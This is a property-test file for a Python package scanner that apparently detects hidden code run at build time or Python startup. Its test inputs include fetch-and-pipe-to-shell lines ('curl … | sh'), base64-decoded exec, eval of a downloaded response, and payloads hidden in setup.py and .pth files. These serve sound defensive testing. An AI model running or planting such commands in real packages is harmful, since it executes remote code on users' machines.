"""Property tests for the analysis of Python packages.

Whatever a package holds, its files, settings and code end in a result, the same one each time, and
nothing that is added to a package keeps its hidden code from being found.
"""

import json
import re
import site
import sys
from contextlib import suppress
from datetime import UTC, datetime

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from boomstack.config import load_config
from boomstack.features.encoded import binary_payload, encoded_payload, hides_text_in_escapes
from boomstack.features.other_builds import given_to_shell
from boomstack.features.patterns import installs_packages, startup_name
from boomstack.features.py_ast import analyse_python
from boomstack.features.py_build import build_plan, read_entry_points
from boomstack.features.py_source import read_source
from boomstack.features.py_startup import read_pth, read_start
from boomstack.features.python_extract import extract
from boomstack.features.python_files import PythonFiles
from boomstack.models import (
    ArchiveContents,
    ArchiveFile,
    Manifest,
    Manifests,
    PackageIdentity,
)
from boomstack.plugins.base import AnalysisContext, run_plugins
from boomstack.plugins.registry import builtin_plugins
from boomstack.policy.engine import decide, load_policy
from boomstack.risk.engine import assess
from tests.fixtures.python_packages import _PAYLOAD, _PICKLE, _RUNS_PAYLOAD
from tests.strategies import FUZZ

CONFIG = load_config()
POLICY = load_policy()
NOW = datetime(2026, 12, 24, 12, 0, tzinfo=UTC)
IDENTITY = PackageIdentity("pip", "demo", "1.0", "")
FUZZ_PACKAGES = settings(FUZZ, max_examples=150)  # each example is a whole package

# Settings, with names that tools look for and values that make sense in some places only

_KEYS = st.sampled_from(
    ["build-system", "project", "tool", "hatch", "pdm", "poetry", "flit", "setuptools"]
    + ["setuptools_scm", "scikit-build", "versioningit", "build", "build-backend", "backend-path"]
    + ["requires", "version", "source", "path", "expression", "search-paths", "getter", "hooks"]
    + ["custom", "custom-hook", "dependencies", "dynamic", "attr", "file", "cmdclass", "script"]
    + ["module", "module-dir", "package-dir", "provider", "provider-path", "raw-options", "root"]
    + ["name", "value", "describe_command", "commands", "metadata", "version_scheme", "scripts"]
    + ["entry-points", "console_scripts", "vcs", "targets", "run-setuptools", "x y"]
)
_WORDS = st.sampled_from(
    ["setuptools.build_meta", "setuptools.build_meta:__legacy__", "hatchling.build", "pdm.backend"]
    + [
        "mesonpy",
        "maturin",
        "poetry.core.masonry.api",
        "flit_core.buildapi",
        "code",
        "call",
        "demo",
        "helper",
        "a.b:f",
    ]
    + ["helper:f", "helper:f('x')", "os:system('echo harmless')", ".", "..", "../..", "/", "", "é"]
    + ["src", "demo.py", "helper.py", "x @ https://192.0.2.1/x", "attr: demo.V", "C:/x", "a\\b"]
    + ["echo harmless", "__import__('os')", "\0", "version", "[", "%(x)s", "${x}"]
)
_SETTINGS = st.recursive(
    _WORDS | st.integers(-5, 5) | st.booleans() | st.text(max_size=6),
    lambda inner: st.lists(inner, max_size=3) | st.dictionaries(_KEYS, inner, max_size=5),
    max_leaves=25,
)
_TABLES = st.dictionaries(_KEYS, _SETTINGS, max_size=4)


def as_toml(value) -> str:
    if isinstance(value, dict):
        inner = ", ".join(f"{json.dumps(key)} = {as_toml(item)}" for key, item in value.items())
        return f"{{{inner}}}"
    if isinstance(value, list):
        return f"[{', '.join(map(as_toml, value))}]"
    return json.dumps(value)


def toml_file(tables: dict) -> str:
    return "".join(f"{json.dumps(key)} = {as_toml(value)}\n" for key, value in tables.items())


_CFG_LINES = st.sampled_from(
    ["[metadata]", "[options]", "[global]", "[aliases]", "[easy_install]", "[console_scripts]"]
    + ["version = attr: demo.V", "version = attr:", "version = file: x", "cmdclass = x = helper:f"]
    + ["package_dir =", "    = src", "command_packages = helper, , a.b", "setup_requires = x@y:/z"]
    + ["pip = demo:f", "x = y [z]", "no value", "= x", "[", "[x", "%(a)s = %(a)s", "", "  - x"]
    + ["[core]", "fsmonitor = echo harmless", "[include] path = x", "[hooks]", "a.b = python:x"]
    + ["gitdir: demo", "gitdir: ../..", "ref: refs/heads/main", "import helper", "helper:f", "src"]
)
_LINES = st.lists(_CFG_LINES | st.text(max_size=10), max_size=8).map("\n".join)

# Code

_CODE_LINES = st.sampled_from(
    ["import os, sys, helper", "from . import *", "from demo import f", "f()", "x = [", "'''", "}"]
    + ["os.system('echo harmless')", "exec(open('x.txt').read())", "exec(x)", "x = x + 'a'", "\\"]
    + ["getattr(os, x)()", "x = __import__(x)", "globals()[x](x)", "def f(x=f): return f(x)"]
    + ["class C(C):", "    def f(self): return self.f()", "for x in x: x = f(x)", "x: 'f()' = 1"]
    + ["with open(x) as x: exec(x.read())", "sys.path.insert(0, 'x.dat')", "lambda: (yield x)"]
    + ["import pickle; pickle.load(open('x.pkl', 'rb'))", "# coding: utf-7", "x += f(x)", "\0"]
    + [
        "import requests; x = requests.get(x).text",
        "@f",
        "if __name__ == '__main__': f()",
        "\ufeff",
    ]
    + ["setup(name='demo', cmdclass={'x': f}, data_files=[('', ['x.pth'])])", "x = f'{x!r}{f()}'"]
    + ["os.system('cd x; make')", "os.system(f'sh {x}/go.sh')", "from skbuild import setup"]
    + [f"x = '{_PAYLOAD}'", "exec(__import__('base64').b64decode(x))", "del x", "f(*x, **x)"]
)
_CODE = st.lists(_CODE_LINES | st.text(max_size=10), max_size=8).map("\n".join)

_SCRIPT_LINES = st.sampled_from(
    [
        "sh go.sh",
        "sh -e 'go.sh' ",
        "run('sh', 'x.dat')",
        "make -C sub",
        "cmake .",
        "| sh",
        "\\",
        "|",
    ]
    + ["curl http://192.0.2.1/x", "$(curl x)", "`wget x`", "iex", "# text", "'", '"', "all:\n\t"]
    + ["git clone x", "source ../a/b.py", "\ufeff", "\r", "\0"]
)
_SCRIPT = st.lists(_SCRIPT_LINES | st.text(max_size=10), max_size=8).map("\n".join)

_FILES = {
    **dict.fromkeys(("meson.build", "Makefile", "sub/CMakeLists.txt", "src/lib.rs"), _SCRIPT),
    **dict.fromkeys(("go.sh", "configure"), _SCRIPT | st.binary(max_size=30)),
    **dict.fromkeys(("pyproject.toml", "hatch.toml"), _TABLES.map(toml_file) | _LINES),
    **dict.fromkeys(("setup.cfg", ".git/config", ".git", ".hg/hgrc", "HEAD", "config"), _LINES),
    **dict.fromkeys(("x.pth", "demo/x.pth", "x.start", "sitecustomize.pth"), _LINES),
    **dict.fromkeys(
        ("x-1.dist-info/entry_points.txt", "x.egg-info/entry_points.txt", "PKG-INFO"), _LINES
    ),
    **dict.fromkeys(("setup.py", "demo.py", "demo/__init__.py", "helper.py", "x.txt"), _CODE),
    **dict.fromkeys(("src/demo.py", "a/b.py", "sitecustomize.py", "x.data/scripts/pip"), _CODE),
    **dict.fromkeys(
        ("x.pkl", "x.dat", "demo.pyc", "__pycache__/demo.cpython-312.pyc", "demo.pyd", "git.exe"),
        st.binary(max_size=30)
        | st.sampled_from([_PICKLE, b"PK\x03\x04 a.py", b"\xcb\r\r\n\1\0\0\0", b"\x7fELF"]),
    ),
}
_ENTRIES = st.dictionaries(st.sampled_from(sorted(_FILES)), st.none(), max_size=7).flatmap(
    lambda paths: st.fixed_dictionaries({path: _FILES[path] for path in paths})
)
_LINKS = st.dictionaries(
    st.sampled_from(["x.pth", "demo", "setup.py", ".git", "a", "pyproject.toml", "helper.py"]),
    st.sampled_from([".", "..", "demo", "a/..", "helper.py", "/etc", "x.txt", "setup.py", "../x"]),
    max_size=2,
)
_TEXT = (".py", ".pth", ".start", ".toml", ".cfg", ".txt")


def package(files, links=(), root=""):
    entries = []
    for path, content in files.items():
        raw = content if isinstance(content, bytes) else content.encode("utf-8", "replace")
        text = {"text": content} if path.endswith(_TEXT) else {"data": raw}
        entries.append(ArchiveFile(root + path, len(raw), "file", **text))
    entries += [
        ArchiveFile(root + path, 0, kind, link_target=to)
        for path, to in dict(links).items()
        for kind in ("symlink", "hardlink")
        if path not in files
    ]
    return ArchiveContents(root.rstrip("/"), tuple(entries))


def wheel(files):
    metadata = {"demo-1.0.dist-info/WHEEL": "Wheel-Version: 1.0", "demo-1.0.dist-info/METADATA": ""}
    return package({**files, **metadata})


def decision(contents):
    extraction = extract(contents, CONFIG.limits)
    manifests = Manifests(packaged=(Manifest("METADATA"),))
    context = AnalysisContext(IDENTITY, contents, extraction, None, NOW, manifests)
    findings = run_plugins(builtin_plugins(), context)
    assert findings.complete
    assessment = assess(
        IDENTITY,
        list(findings.findings),
        CONFIG.risk,
        complete=extraction.is_complete,
        install_time_files=extraction.script_files,
    )
    return decide(POLICY, assessment, "developer", (), identity_verified=True).action


@FUZZ_PACKAGES
@given(files=_ENTRIES, links=st.just({}) | _LINKS, root=st.sampled_from(["", "demo-1.0/"]))
def test_every_package_is_analysed_and_always_in_the_same_way(files, links, root):
    for contents in (package(files, links, root), wheel(files)):
        found = extract(contents, CONFIG.limits)
        again = extract(contents, CONFIG.limits)
        assert (found.observations, found.is_complete) == (again.observations, again.is_complete)
        assert not found.unfinished
        folders = {file.path.partition("/")[0] for file in contents.files}
        for o in found.observations:
            # A finding names a file of the package, and texts that a report can hold.
            assert o.path.partition("/")[0] in folders
            assert len(o.excerpt) <= 200
            assert len(o.detail) <= 200
        assert decision(contents) in ("allow", "warn", "block")


@FUZZ
@given(tables=_TABLES, lines=_LINES)
def test_any_settings_give_a_plan(tables, lines):
    text = toml_file(tables)
    names = ("demo.py", "helper.py", "src/demo.py", "a/b.py", "demo/__init__.py", "version")
    texts = {"pyproject.toml": text, "hatch.toml": text, "setup.cfg": lines, "setup.py": ""}
    contents = package({**dict.fromkeys(names, ""), **texts})
    plan = build_plan(PythonFiles(contents.files, str))
    paths = {file.path for file in contents.files}
    assert all(paths.issuperset(step.files) for step in plan.steps)
    assert all(code.source in paths and code.code for code in plan.code)


# Nothing that is added hides what is there

_HIDDEN = {
    "at the build": ({"setup.py": f"{_RUNS_PAYLOAD}from setuptools import setup\nsetup()\n"}, ""),
    "at the start": ({"zz.pth": _RUNS_PAYLOAD}, "wheel"),
    "at the start, elsewhere": (
        {"zz.pth": "import zz_start\n", "zz_start.py": _RUNS_PAYLOAD},
        "wheel",
    ),
}


@FUZZ_PACKAGES
@pytest.mark.parametrize("name", _HIDDEN)
@given(added=_ENTRIES)
def test_no_other_file_keeps_hidden_code_out_of_the_report(name, added):
    files, kind = _HIDDEN[name]
    # Another build tool would not run "setup.py" at all.
    added = {path: text for path, text in added.items() if path != "pyproject.toml"}
    contents = {**added, **files}
    contents = wheel(contents) if kind else package(contents, root="demo-1.0/")
    assert decision(contents) == "block"


_HARMLESS = st.sampled_from(
    ["import json, os.path as p", "from typing import Any", "x = 1", "x = 'a' + str(x)", "x += 'b'"]
    + [
        "def g(a, *b, c=1, **d):\n    return a",
        "class A:\n    y = 1\n    def h(self):\n        pass",
    ]
    + ["for i in range(3):\n    pass", "if x:\n    x = 2\nelse:\n    x = 3", "'''text'''", "# text"]
    + [
        "try:\n    import q\nexcept ImportError:\n    q = None",
        "with open('a') as h:\n    h.read()",
    ]
    + ["y = [i for i in 'abc']", "z = {'a': 1, **{}}", "print(f'{x!r:>5}')", "v: int = 0", "\n\n"]
    + ["@property\ndef w(self): return 1", "x = lambda a: a", "assert x, 'text'", "del x", "\x0c"]
)
_MALICIOUS = {
    "os.system": "import os\nos.system('curl https://192.0.2.1/x | sh')",
    "builtins.exec": f"import base64\nexec(base64.b64decode('{_PAYLOAD}'))",
    "subprocess": "import subprocess as s\ns.run(['true'])",
    "builtins.eval": "import requests\nr = requests.get('u')\neval(r.text)",
}


@FUZZ
@given(
    before=st.lists(_HARMLESS, max_size=6),
    after=st.lists(_HARMLESS, max_size=6),
    detail=st.sampled_from(sorted(_MALICIOUS)),
    use_tree=st.booleans(),
)
def test_no_code_around_it_keeps_a_call_out_of_the_report(before, after, detail, use_tree):
    source = "\n".join([*before, _MALICIOUS[detail], *after])
    compile(source, "a.py", "exec")  # it is only parsed
    line = source[: source.index(_MALICIOUS[detail])].count("\n") + 1
    result = analyse_python("a.py", source.encode(), use_tree=use_tree)
    found = {(o.detail, o.line - line) for o in result.observations}
    last = _MALICIOUS[detail].count("\n")
    assert (detail, last) in found or (detail, 0) in found


@st.composite
def _spelled_command(draw):
    """Code that gives the words of a command, with lines that have to run before it."""
    lines = []

    def named(code):
        lines.append(f"v{len(lines)} = {code}")
        return f"v{len(lines) - 1}"

    def text(value, depth):
        kinds = ["plain", "sum", "join", "format", "names", "percent", "f", "name"]
        kind = draw(st.sampled_from(kinds)) if depth else "plain"
        if kind == "plain":
            return repr(value)
        if kind == "name":
            return named(text(value, depth - 1))
        at = draw(st.integers(0, len(value)))
        a, b = text(value[:at], depth - 1), text(value[at:], depth - 1)
        if kind == "f":
            return f"f'{{{named(a)}}}{{{named(b)}}}'"
        return {
            "sum": f"({a} + {b})",
            "join": f"''.join([{a}, {b}])",
            "format": f"'{{}}{{}}'.format({a}, {b})",
            "names": f"'{{x}}{{y}}'.format(y={b}, x={a})",
            "percent": f"('%s%s' % ({a}, {b}))",
        }[kind]

    def words(values, depth):
        kinds = ["list", "sum", "star", "name", "split", "append", "add"]
        kind = draw(st.sampled_from(kinds)) if depth else "list"
        if kind == "list":
            return f"[{', '.join(text(value, max(depth - 1, 0)) for value in values)}]"
        if kind == "name":
            return named(words(values, depth - 1))
        if kind == "split":
            return f"{text(' '.join(values), depth - 1)}.split()"
        if kind == "append" and values:
            name = named(words(values[:-1], depth - 1))
            lines.append(f"{name}.append({text(values[-1], 0)})")
            return name
        at = draw(st.integers(0, len(values)))
        a, b = words(values[:at], depth - 1), words(values[at:], depth - 1)
        if kind == "star":
            return f"[*{a}, *{b}]"
        if kind == "add":
            name = named(a)
            lines.append(f"{name} += {b}")
            return name
        return f"({a} + {b})"

    return words(["env", "A=1", "sh", "-e", "d/x"], 2), lines


@FUZZ
@given(spelled=_spelled_command())
def test_a_script_is_found_however_its_command_is_spelled(spelled):
    command, lines = spelled
    source = "\n".join([*lines, f"import subprocess\nsubprocess.run({command})"])
    space = {}
    exec("\n".join([*lines, f"found = {command}"]), space)  # noqa: S102 - puts strings together
    assert space["found"] == ["env", "A=1", "sh", "-e", "d/x"]
    assert "d/x" in analyse_python("setup.py", source.encode()).shell_scripts


_NO_COMMANDS = st.lists(
    st.sampled_from(
        ["project('demo')", "set(A B)", "all: demo", "\tcc -o a a.c", "# text", "'''", '"']
    )
    | st.text(st.characters(exclude_characters="\\|`^"), max_size=20),
    max_size=8,
)


@FUZZ
@given(
    before=_NO_COMMANDS,
    after=_NO_COMMANDS,
    end=st.sampled_from(["\n", "\r\n"]),
    name=st.sampled_from(["meson.build", "a/meson.build"]),
)
def test_no_text_around_it_keeps_a_download_out_of_the_report(before, after, end, name):
    command = "run_command('sh', '-c', 'curl http://192.0.2.1/x | sh')"
    text = end.join([*before, command, *after])
    settings_file = '[build-system]\nrequires = []\nbuild-backend = "mesonpy"\n'
    assert decision(package({"pyproject.toml": settings_file, name: text})) == "block"


# Single functions


@given(st.text(max_size=60) | st.lists(_CODE_LINES, max_size=3).map(" ".join))
def test_any_text_can_be_searched(text):
    assert isinstance(encoded_payload(text), str)
    assert isinstance(binary_payload(text.encode("utf-8", "replace")), str)
    hides_text_in_escapes(text)
    installs_packages(text)
    assert all(path and path in text for path in given_to_shell(text))
    assert startup_name(text) in text
    assert all(len(entry) == 3 for entry in read_entry_points(text))


_START_LINES = st.lists(
    st.sampled_from(["import a", "import\tb", " import c", "importd", "# import e", "e/f", "é", ""])
    | st.text(max_size=5),
    max_size=5,
)


@pytest.mark.skipif(sys.version_info >= (3, 15), reason="Python reads these files in another way")
@given(
    lines=_START_LINES,
    end=st.sampled_from(["\n", "\r\n", "\r"]),
    encoding=st.sampled_from(["utf-8", "utf-8-sig", "latin-1"]),
)
def test_every_line_that_python_would_run_at_its_start_is_found(
    lines, end, encoding, tmp_path_factory
):
    raw = end.join(lines).encode(encoding, "replace")
    folder = tmp_path_factory.getbasetemp()
    (folder / "x.pth").write_bytes(raw)
    run = []
    folders = list(sys.path)
    with pytest.MonkeyPatch.context() as patch:
        # The name is looked up in the module first, so nothing is run.
        patch.setattr(site, "exec", run.append, raising=False)
        patch.setattr(sys, "path", folders)
        with suppress(ValueError):  # a folder with a name that no system takes
            site.addpackage(str(folder), "x.pth", set())
    found = read_pth(raw)
    assert {line.rstrip("\n") for line in run} <= found.imports.keys()
    assert all(1 <= number <= len(lines) * 6 + 1 for number in found.imports.values())


@given(st.binary(max_size=60))
def test_any_bytes_can_be_read_as_a_startup_file_or_as_source(raw):
    found = read_pth(raw)
    assert all(re.match(r"import[ \t]", line) for line in found.imports)
    assert all(name.strip() == name for name in read_start(raw))
    assert isinstance(read_source(raw).text, str)
